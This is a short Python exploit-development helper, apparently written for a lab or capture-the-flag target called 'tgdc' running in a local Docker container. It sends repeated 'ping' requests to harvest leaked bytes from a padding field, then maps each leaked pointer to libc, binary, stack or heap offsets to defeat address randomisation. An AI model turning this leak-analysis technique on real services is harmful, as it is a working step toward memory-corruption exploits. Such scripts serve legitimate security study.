import sys, struct, subprocess
exec(open("leak.py").read().split("best = b")[0])
best=b""
for k in range(8):
    s.send_encrypted(i32(C["ping"]) + i64(k)); a=s.recv_encrypted()
    if len(a["padding"])>len(best): best=a["padding"]
maps=subprocess.run(["docker","exec","rb","sh","-c",
 "for p in /proc/[0-9]*; do grep -ql /usr/local/bin/tgdc $p/maps && cat $p/maps; done"],
 capture_output=True,text=True).stdout
regs=[]
for ln in maps.splitlines():
    if '-' not in ln.split()[0]: continue
    a0,a1=ln.split()[0].split('-'); a0=int(a0,16); a1=int(a1,16)
    name=ln.split()[-1] if ln.split()[-1].startswith('/') or ln.split()[-1].startswith('[') else 'anon'
    key='libc' if 'libc.so' in name else 'tgdc' if '/tgdc' in name else 'ld' if 'ld-linux' in name else 'stack' if 'stack' in name else 'heap' if 'heap' in name else None
    if key: regs.append((a0,a1,key,ln.split()[0].split('-')[0]))
# base per module = lowest start
base={}
for a0,a1,k,_ in regs:
    base[k]=min(base.get(k,a0),a0)
print("len",len(best))
for o in range(0,len(best)-7,8):
    v=struct.unpack_from("<Q",best,o)[0]
    for a0,a1,k,_ in regs:
        if a0<=v<a1:
            print(hex(o),k,hex(v-base[k])); break
